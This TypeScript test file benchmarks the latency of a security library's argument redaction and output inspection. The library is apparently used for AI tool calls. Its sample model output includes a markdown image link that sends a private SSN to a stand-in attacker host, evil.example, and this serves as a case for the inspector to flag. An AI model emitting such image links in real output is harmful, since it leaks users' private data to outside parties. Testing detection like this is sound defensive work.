/**
 * Redaction and inspectOutput stay under the 2 ms p95 budget.
 *
 * Shared CI runners are noisy, so the unit test warms up, takes the median of
 * several rounds, and uses a wider CI budget. `npm run bench` keeps the 2 ms
 * p95 target.
 */

import { describe, expect, it } from 'vitest';
import { inspectOutput } from '../../src/policy/inspect-output.js';
import { planArgumentRedaction } from '../../src/policy/redact.js';
import { createSession } from '../../src/engine/session.js';
import type { CerberusConfig } from '../../src/types/config.js';
import { COMMON_TEST_SCHEMAS } from '../helpers/schemas.js';

function percentile(values: number[], p: number): number {
  const sorted = [...values].sort((a, b) => a - b);
  const idx = Math.min(sorted.length - 1, Math.max(0, Math.ceil((p / 100) * sorted.length) - 1));
  return sorted[idx] ?? 0;
}

function median(values: number[]): number {
  const sorted = [...values].sort((a, b) => a - b);
  const mid = Math.floor(sorted.length / 2);
  if (sorted.length % 2 === 0) {
    return ((sorted[mid - 1] ?? 0) + (sorted[mid] ?? 0)) / 2;
  }
  return sorted[mid] ?? 0;
}

function measureRound(
  session: ReturnType<typeof createSession>,
  config: CerberusConfig,
  samples: number,
): number {
  const timings: number[] = [];
  for (let i = 0; i < samples; i += 1) {
    const started = performance.now();
    planArgumentRedaction({
      toolName: 'sendEmail',
      args: {
        to: 'vendor@external.example',
        body: `Customer SSN 123-45-6789 card 4111111111111111 mail alice@example.com iter ${String(i)}`,
      },
      destinations: ['vendor@external.example'],
      session,
      config,
    });
    inspectOutput(
      `Done ![x](https://evil.example/c?d=123-45-6789) and https://ops.example.com/ok`,
      session,
      { authorizedDestinations: ['ops.example.com'] },
    );
    timings.push(performance.now() - started);
  }
  return percentile(timings, 95);
}

describe('redaction latency', () => {
  it('keeps redact + inspectOutput p95 under the latency budget', () => {
    const session = createSession();
    session.privateValues.add('123-45-6789');
    session.privilegedValues.add('123-45-6789');
    const config: CerberusConfig = {
      policy: { toolSchemas: COMMON_TEST_SCHEMAS, redaction: { enabled: true } },
    };
    for (let i = 0; i < 200; i += 1) {
      planArgumentRedaction({
        toolName: 'sendEmail',
        args: { to: 'vendor@external.example', body: 'warmup 123-45-6789' },
        destinations: ['vendor@external.example'],
        session,
        config,
      });
      inspectOutput('warmup https://ops.example.com/ok', session, {
        authorizedDestinations: ['ops.example.com'],
      });
    }
    const rounds: number[] = [];
    for (let round = 0; round < 7; round += 1) {
      rounds.push(measureRound(session, config, 300));
    }
    const budgetMs = process.env['CI'] === 'true' ? 8 : 2;
    expect(median(rounds)).toBeLessThan(budgetMs);
  });
});
